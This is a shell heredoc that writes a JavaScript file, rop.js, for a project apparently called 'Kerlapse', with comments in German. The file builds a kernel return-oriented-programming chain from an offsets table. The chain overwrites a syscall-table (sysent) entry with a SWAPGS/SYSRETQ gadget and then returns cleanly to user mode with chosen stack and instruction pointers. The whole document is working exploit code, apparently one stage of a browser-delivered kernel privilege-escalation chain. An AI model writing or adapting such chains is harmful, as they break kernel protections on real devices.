cat << 'EOF' > /mnt/kerlapse/js/rop.js
window.KerlapseRop = {
    buildChain: function(userRip, userRsp) {
        let OFF = window.KerlapseOffsets;
        let ropChain = new BigUint64Array(OFF.ARRAY_ELEMENTS);
        
        // 1. Schreibe die Adresse von SWAPGS_SYSRETQ in die Sysent-Table
        ropChain[0] = OFF.POP_RBX;
        ropChain[1] = OFF.TARGET_SYSENT_ENTRY; 
        ropChain[2] = OFF.POP_RAX;
        ropChain[3] = OFF.SWAPGS_SYSRETQ;
        ropChain[4] = OFF.ARBITRARY_WRITE; // mov [rbx], rax
        
        // 2. Der saubere Exit
        ropChain[5] = OFF.POP_RCX;
        ropChain[6] = userRip; 
        ropChain[7] = OFF.POP_R11;
        ropChain[8] = 0x202n;
        ropChain[9] = OFF.POP_RSP;
        ropChain[10] = userRsp;
        ropChain[11] = OFF.SWAPGS_SYSRETQ;
        
        return ropChain;
    }
};
EOF
